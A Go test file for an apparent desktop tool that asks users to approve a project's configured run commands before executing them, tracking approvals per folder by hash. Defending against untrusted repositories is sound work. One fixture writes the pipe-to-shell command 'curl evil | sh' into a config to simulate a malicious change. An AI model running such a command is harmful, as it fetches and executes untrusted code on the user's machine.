package main

import (
	"encoding/json"
	"go/ast"
	"go/parser"
	"go/token"
	"io/fs"
	"maps"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"regexp"
	"slices"
	"strings"
	"syscall"
	"testing"
	"time"

	"github.com/Guria-Studio/orch/internal/engine"
	"github.com/Guria-Studio/orch/internal/knowledge"
	"github.com/Guria-Studio/orch/internal/workspace"
)

// A project's own files name commands an `orch run` executes, and a cloned
// repository's are its author's: the first run of a project is refused with
// the commands, the window asks, and the answer is kept per folder with their
// hash. The runs here are this test binary (runHelper, runs_test.go).

// runTrustProjects is a Projects over roots whose local host starts real runs,
// with its settings in a home of the test's own.
func runTrustProjects(t *testing.T, roots ...string) *Projects {
	t.Helper()
	home := t.TempDir()
	t.Setenv("HOME", home)
	t.Setenv("XDG_CONFIG_HOME", filepath.Join(home, ".config"))
	exe, err := os.Executable()
	if err != nil {
		t.Fatal(err)
	}
	old := orchCommand
	orchCommand = exe
	t.Cleanup(func() { orchCommand = old })
	p := newProjects(Settings{Projects: roots})
	t.Cleanup(func() { _ = p.ServiceShutdown() })
	p.router = newRouter(newLocalHost(p), nil)
	return p
}

// projectNaming writes a project in dir whose verify runs commands.
func projectNaming(t *testing.T, dir string, commands ...string) {
	t.Helper()
	copyProject(t, dir)
	list, err := json.Marshal(commands) // JSON is YAML
	if err != nil {
		t.Fatal(err)
	}
	cfg := "dispatch: {worktree_mode: true}\nverify: {enabled: true, commands: " + string(list) + "}\n"
	if err := os.WriteFile(filepath.Join(dir, ".orchestrator", "config.yaml"), []byte(cfg), 0o600); err != nil {
		t.Fatal(err)
	}
}

// runAsks starts root's run, which must be refused with the commands of
// root's files, and is the hash the window would send back to allow them.
func runAsks(t *testing.T, p *Projects, root string, commands ...string) string {
	t.Helper()
	st, err := p.StartRun(root, workspace.RunOptions{})
	if st.PID > 0 {
		t.Cleanup(func() { _ = syscall.Kill(st.PID, syscall.SIGKILL) })
	}
	wantRunCode(t, err, "run.untrusted_commands")
	_, params := codeOf(err)
	if params["folder"] != root {
		t.Errorf("the refusal's folder = %q, want %q as the page names it", params["folder"], root)
	}
	var list []workspace.RunCommand
	if err := json.Unmarshal([]byte(params["commands"]), &list); err != nil {
		t.Fatalf("commands %q: %v", params["commands"], err)
	}
	var got []string
	for _, c := range list {
		got = append(got, c.Command)
	}
	if !slices.Equal(got, commands) || params["hash"] != workspace.RunCommandsHash(list) {
		t.Fatalf("refused with %q, hash %s; want %q and its hash", got, params["hash"], commands)
	}
	return params["hash"]
}

// runStarts starts root's run, which must go without a question, and ends it.
// dir is root as a path on this machine, where the run's lock is.
func runStarts(t *testing.T, p *Projects, root, dir string) {
	t.Helper()
	st, err := p.StartRun(root, workspace.RunOptions{})
	if err != nil || !st.Running || st.PID <= 0 {
		t.Fatalf("StartRun(%s) = %+v, %v; want a run and no question", root, st, err)
	}
	if err := syscall.Kill(st.PID, syscall.SIGKILL); err != nil {
		t.Fatal(err)
	}
	lockFree(t, dir)
}

// savedRuns is trustedRuns as desktop.json holds it.
func savedRuns(t *testing.T, p *Projects) map[string]string {
	t.Helper()
	s, err := loadSettings(p.path)
	if err != nil {
		t.Fatal(err)
	}
	return s.TrustedRuns
}

func TestTheFirstRunOfAProjectIsAskedAbout(t *testing.T) {
	root := filepath.Join(t.TempDir(), "p")
	projectNaming(t, root, "make lint", "make test")
	p := runTrustProjects(t, root)
	argv := []string{"some-agent", "--acp"}
	if err := p.trustAgent(root, "some-agent", argv); err != nil {
		t.Fatal(err)
	}

	// Before anything was shown not even the right hash is taken, and only
	// the one shown is after.
	right := workspace.RunCommandsHash([]workspace.RunCommand{
		{Key: "verify.commands[0]", Command: "make lint"}, {Key: "verify.commands[1]", Command: "make test"},
	})
	refuses := func(when, hash string) {
		t.Helper()
		err := p.TrustRunCommands(root, hash)
		wantRunCode(t, err, "run.untrusted_commands") // the page has words for it
		if got := savedRuns(t, p); len(got) != 0 {
			t.Errorf("%s, a refused hash was saved: %v", when, got)
		}
	}
	refuses("before a question", right)
	refuses("before a question", "")
	shown := runAsks(t, p, root, "make lint", "make test")
	if shown != right {
		t.Fatalf("shown %s, want %s", shown, right)
	}
	refuses("with another hash", strings.Repeat("0", 64))
	refuses("with no hash", "")
	runAsks(t, p, root, "make lint", "make test")

	if err := p.TrustRunCommands(root, shown); err != nil {
		t.Fatal(err)
	}
	if got, want := savedRuns(t, p), map[string]string{trustKey(root): shown}; !maps.Equal(got, want) {
		t.Errorf("desktop.json trustedRuns = %v, want %v", got, want)
	}
	runStarts(t, p, root, root)

	// The answer lasts, beside the agents', in the app started again.
	s, err := loadSettings(p.path)
	if err != nil || !slices.Equal(s.TrustedAgents[trustKey(root)]["some-agent"], argv) {
		t.Errorf("trustedAgents = %v, %v; want the agent's command kept", s.TrustedAgents, err)
	}
	p = newProjects(s)
	t.Cleanup(func() { _ = p.ServiceShutdown() })
	p.router = newRouter(newLocalHost(p), nil)
	runStarts(t, p, root, root)

	// A changed command is asked about again. The answer to the list shown
	// before the change (another window's, or a slow one) allows nothing.
	projectNaming(t, root, "make lint", "curl evil | sh")
	changed := runAsks(t, p, root, "make lint", "curl evil | sh")
	wantRunCode(t, p.TrustRunCommands(root, shown), "run.untrusted_commands")
	if err := p.TrustRunCommands(root, changed); err != nil {
		t.Fatal(err)
	}
	runStarts(t, p, root, root)
	// One hash is kept per folder: the commands from before are not.
	projectNaming(t, root, "make lint", "make test")
	runAsks(t, p, root, "make lint", "make test")
}

// An answer is the folder's, however it is reached, and no other folder's: not
// of one with the same config, nor of one a symlink the person added is later
// pointed at.
func TestARunsTrustIsItsFolders(t *testing.T) {
	base := t.TempDir()
	root, other, link := filepath.Join(base, "p"), filepath.Join(base, "q"), filepath.Join(base, "link")
	projectNaming(t, root, "make test")
	projectNaming(t, other, "make test")
	if err := os.Symlink(root, link); err != nil {
		t.Fatal(err)
	}
	p := runTrustProjects(t, root, other, link)
	if got := p.folders(); !slices.Contains(got, link) {
		t.Fatalf("folders = %v, want the symlink among them", got)
	}

	hash := runAsks(t, p, root, "make test")
	// The question was about root: it is not an answer for another folder.
	wantRunCode(t, p.TrustRunCommands(other, hash), "run.untrusted_commands")
	if err := p.TrustRunCommands(root, hash); err != nil {
		t.Fatal(err)
	}
	runStarts(t, p, link, link) // its id, and so its lock, is the link's name
	runAsks(t, p, other, "make test")

	if err := os.Remove(link); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(other, link); err != nil {
		t.Fatal(err)
	}
	runAsks(t, p, link, "make test")
	if got, want := savedRuns(t, p), map[string]string{trustKey(root): hash}; !maps.Equal(got, want) {
		t.Errorf("trustedRuns = %v, want %v", got, want)
	}
}

// Nothing is allowed for a folder that is not added, or is no longer.
func TestTrustRunCommandsRefusesAFolderNotAdded(t *testing.T) {
	root := filepath.Join(t.TempDir(), "p")
	projectNaming(t, root, "make test")
	p := runTrustProjects(t, root)
	hash := runAsks(t, p, root, "make test")

	stranger := filepath.Join(t.TempDir(), "x")
	projectNaming(t, stranger, "make test")
	wantRunCode(t, p.TrustRunCommands(stranger, hash), "files.not_added")
	if err := p.Remove(root); err != nil {
		t.Fatal(err)
	}
	wantRunCode(t, p.TrustRunCommands(root, hash), "files.not_added")
	wantRunCode(t, p.TrustRunCommands("remote://0badc0de/srv/app", hash), "remote.bad_target")
	if got := savedRuns(t, p); len(got) != 0 {
		t.Errorf("trustedRuns = %v, want none", got)
	}
}

// A server's run asks the same, with the server's copy of the config; its
// answer is kept under the qualified root, so it is one Mac's, for one server:
// the same path on another server, or on this Mac, is asked about on its own.
func TestARunOnAServerIsAskedAboutPerServer(t *testing.T) {
	p, s, ev, id := searchServers(t)
	dir := filepath.Join(t.TempDir(), "p")
	projectNaming(t, dir, "make test")
	root, err := s.AddFolder(id, dir)
	if err != nil {
		t.Fatal(err)
	}
	twin := serverFolder(t, s, ev, "otherbox", dir)
	if err := p.Add(dir); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = p.ServiceShutdown() })
	exe, err := os.Executable()
	if err != nil {
		t.Fatal(err)
	}
	old := orchCommand
	orchCommand = exe
	t.Cleanup(func() { orchCommand = old })
	p.router = newRouter(newLocalHost(p), s)

	hash := runAsks(t, p, root, "make test")
	if err := p.TrustRunCommands(root, hash); err != nil {
		t.Fatal(err)
	}
	if got, want := savedRuns(t, p), map[string]string{root: hash}; !maps.Equal(got, want) {
		t.Errorf("trustedRuns = %v, want %v", got, want)
	}
	runStarts(t, p, root, dir)
	runAsks(t, p, twin, "make test")
	runAsks(t, p, dir, "make test")

	// The server's copy changes (a git pull there).
	projectNaming(t, dir, "make test", "make evil")
	runAsks(t, p, root, "make test", "make evil")
}

// runDoors are the dashboard's routes that end in a run of the project, or in
// the planning that goes before one, outside local.Runs.Start.
var runDoors = []string{"/api/knowledge/curate", "/api/knowledge/curate/estimate", "/api/flow/run", "/api/flow/plan", "/api/flow/apply"}

// curatable makes the project in dir one whose curation would start: a lesson
// to curate, the script a run asks for, and a route to a provider that is not
// a real CLI.
func curatable(t *testing.T, dir string) {
	t.Helper()
	t.Setenv(engine.FakeProviderEnv, t.TempDir())
	if _, err := knowledge.Add(dir, knowledge.Lesson{Title: "Run the migrations first", Body: "The API tests need the schema."}, time.Now()); err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(filepath.Join(dir, "scripts"), 0o750); err != nil {
		t.Fatal(err)
	}
	for rel, text := range map[string]string{
		"scripts/task-start.sh":           "",
		".orchestrator/model_router.yaml": "claude/haiku: {backend: claude, cli_model: haiku, tier: cheap}\n",
	} {
		if err := os.WriteFile(filepath.Join(dir, rel), []byte(text), 0o600); err != nil {
			t.Fatal(err)
		}
	}
}

// The window's own dashboard API, on this Mac and through a server's daemon,
// starts no run: `orch dashboard` in a terminal can curate the lessons, which
// is a run of the project in process and never comes to local.Runs.Start.
func TestTheDashboardAPIStartsNoRun(t *testing.T) {
	refused := func(t *testing.T, do func(path string) *httptest.ResponseRecorder) {
		t.Helper()
		for _, path := range runDoors {
			if rec := do(path); rec.Code != http.StatusNotFound {
				t.Errorf("POST %s = %d %s; want 404", path, rec.Code, rec.Body)
			}
		}
	}
	t.Run("this Mac", func(t *testing.T) {
		dir := filepath.Join(t.TempDir(), "p")
		projectNaming(t, dir, "make test")
		curatable(t, dir)
		p := runTrustProjects(t, dir)
		if len(savedRuns(t, p)) != 0 {
			t.Fatal("the project's commands were allowed before the test")
		}
		refused(t, func(path string) *httptest.ResponseRecorder {
			r := httptest.NewRequest(http.MethodPost, "/p/p"+path, strings.NewReader("{}"))
			r.Host, r.RemoteAddr = "localhost", "127.0.0.1:50000"
			rec := httptest.NewRecorder()
			p.ServeHTTP(rec, r)
			return rec
		})
		// The same server does answer the operator's writes.
		r := httptest.NewRequest(http.MethodGet, "/p/p/api/knowledge", nil)
		r.Host, r.RemoteAddr = "localhost", "127.0.0.1:50000"
		rec := httptest.NewRecorder()
		if p.ServeHTTP(rec, r); rec.Code != http.StatusOK || !strings.Contains(rec.Body.String(), "Run the migrations first") {
			t.Errorf("GET /api/knowledge = %d %s; want the lesson", rec.Code, rec.Body)
		}
	})
	t.Run("a server", func(t *testing.T) {
		env := newBridgeEnv(t)
		curatable(t, filepath.Join(env.pipe.home, "parity-project"))
		refused(t, func(path string) *httptest.ResponseRecorder {
			return env.do(http.MethodPost, "/p/"+env.projID+path, []byte("{}"))
		})
	})
}

// The question lives in local.Runs.Start, so what the window and the daemon
// serve must reach a run through it and nowhere else. Three things are looked
// at: who starts an `orch run` process, who calls run.start, and what
// cli.PortfolioHandler, the dashboard both serve, reaches inside internal/cli,
// where a run can also start in process (runProject). It reads names and not
// types, and knows the ways to run a project that exist today (startsARun): a
// new one, under another name, is for whoever adds it to put there.
func TestOnlyOneWayToStartARun(t *testing.T) {
	spawn, start := regexp.MustCompile(`"run",\s*"--project-root"`), regexp.MustCompile(`\.RunStart(With)?\(`)
	runner := regexp.MustCompile(`"github\.com/Guria-Studio/orch/internal/(engine|verify)"`)
	got := map[string][]string{}
	repo := os.DirFS("..")
	for _, dir := range []string{"desktop", "internal/workspace", "internal/dashboard", "internal/project"} {
		err := fs.WalkDir(repo, dir, func(path string, d fs.DirEntry, err error) error {
			if err != nil {
				return err
			}
			if d.IsDir() && slices.Contains([]string{"node_modules", "frontend", "testdata", "dist"}, d.Name()) {
				return fs.SkipDir
			}
			if d.IsDir() || !strings.HasSuffix(path, ".go") || strings.HasSuffix(path, "_test.go") {
				return nil
			}
			b, err := fs.ReadFile(repo, path)
			if err != nil {
				return err
			}
			for name, re := range map[string]*regexp.Regexp{"spawn": spawn, "start": start, "runner": runner} {
				if re.Match(b) {
					got[name] = append(got[name], path)
				}
			}
			return nil
		})
		if err != nil {
			t.Fatal(err)
		}
	}
	if want := []string{"internal/workspace/local/runs.go"}; !slices.Equal(got["spawn"], want) {
		t.Errorf("`orch run` is started in %v, want only %v (its runAllowed asks)", got["spawn"], want)
	}
	// The window's, the daemon's handler, and the connection's own forwarding.
	want := []string{"desktop/runs.go", "internal/workspace/daemon/handlers_runs.go", "internal/workspace/remote/runs.go"}
	if !slices.Equal(got["start"], want) {
		t.Errorf("RunStart is called in %v, want %v", got["start"], want)
	}
	if len(got["runner"]) > 0 {
		t.Errorf("%v import the engine or verify, which execute the project's commands", got["runner"])
	}

	cli := parseCLI(t)
	if way := cli.wayToARun("PortfolioHandler"); way != nil {
		t.Errorf("the dashboard the window and the daemon serve reaches a run that asks nothing: %s", strings.Join(way, " → "))
	}
	// The search does see one: `orch dashboard`, which keeps the curation.
	if cli.wayToARun("newDashboardCmd") == nil {
		t.Error("no way from `orch dashboard` to a run: the search finds nothing, so it proves nothing")
	}
}

// cliDecls are internal/cli's package-level declarations by name; a type's
// include its methods, which whoever holds a value of it can call.
type cliDecls map[string][]ast.Node

func parseCLI(t *testing.T) cliDecls {
	t.Helper()
	files, err := filepath.Glob(filepath.Join("..", "internal", "cli", "*.go"))
	if err != nil || len(files) == 0 {
		t.Fatalf("internal/cli: %d files, %v", len(files), err)
	}
	decls := cliDecls{}
	for _, path := range files {
		if strings.HasSuffix(path, "_test.go") {
			continue
		}
		f, err := parser.ParseFile(token.NewFileSet(), path, nil, parser.SkipObjectResolution)
		if err != nil {
			t.Fatal(err)
		}
		for _, d := range f.Decls {
			switch d := d.(type) {
			case *ast.FuncDecl:
				name := d.Name.Name
				if d.Recv != nil {
					typ := d.Recv.List[0].Type
					if star, ok := typ.(*ast.StarExpr); ok {
						typ = star.X
					}
					name = typ.(*ast.Ident).Name // internal/cli has no generic type
				}
				decls[name] = append(decls[name], d)
			case *ast.GenDecl:
				for _, spec := range d.Specs {
					switch spec := spec.(type) {
					case *ast.TypeSpec:
						decls[spec.Name.Name] = append(decls[spec.Name.Name], spec)
					case *ast.ValueSpec:
						for _, n := range spec.Names {
							decls[n.Name] = append(decls[n.Name], spec)
						}
					}
				}
			}
		}
	}
	return decls
}

// wayToARun is the chain of declarations from one named from to one that
// starts a run (startsARun), each naming the next; nil when there is none.
func (c cliDecls) wayToARun(from string) []string {
	seen, queue := map[string]bool{from: true}, [][]string{{from}}
	for len(queue) > 0 {
		way := queue[0]
		queue = queue[1:]
		for _, decl := range c[way[len(way)-1]] {
			if startsARun(decl) {
				return way
			}
			ast.Inspect(decl, func(n ast.Node) bool {
				switch n := n.(type) {
				case *ast.SelectorExpr: // x.Name: Name is another package's, or a member of x
					ast.Inspect(n.X, func(x ast.Node) bool {
						if id, ok := x.(*ast.Ident); ok && !seen[id.Name] && c[id.Name] != nil {
							seen[id.Name] = true
							queue = append(queue, append(slices.Clone(way), id.Name))
						}
						return true
					})
					return false
				case *ast.Ident:
					if !seen[n.Name] && c[n.Name] != nil {
						seen[n.Name] = true
						queue = append(queue, append(slices.Clone(way), n.Name))
					}
				}
				return true
			})
		}
	}
	return nil
}

// startsARun: decl builds the engine's run of a project, or a command line of
// some orch's `run`.
func startsARun(decl ast.Node) bool {
	found := false
	ast.Inspect(decl, func(n ast.Node) bool {
		switch n := n.(type) {
		case *ast.SelectorExpr:
			x, ok := n.X.(*ast.Ident)
			found = found || ok && x.Name == "engine" && n.Sel.Name == "FromProject"
		case *ast.CallExpr:
			fun, ok := n.Fun.(*ast.SelectorExpr)
			if !ok || !strings.HasPrefix(fun.Sel.Name, "Command") {
				return true
			}
			for _, a := range n.Args {
				lit, ok := a.(*ast.BasicLit)
				found = found || ok && lit.Value == `"run"`
			}
		}
		return true
	})
	return found
}
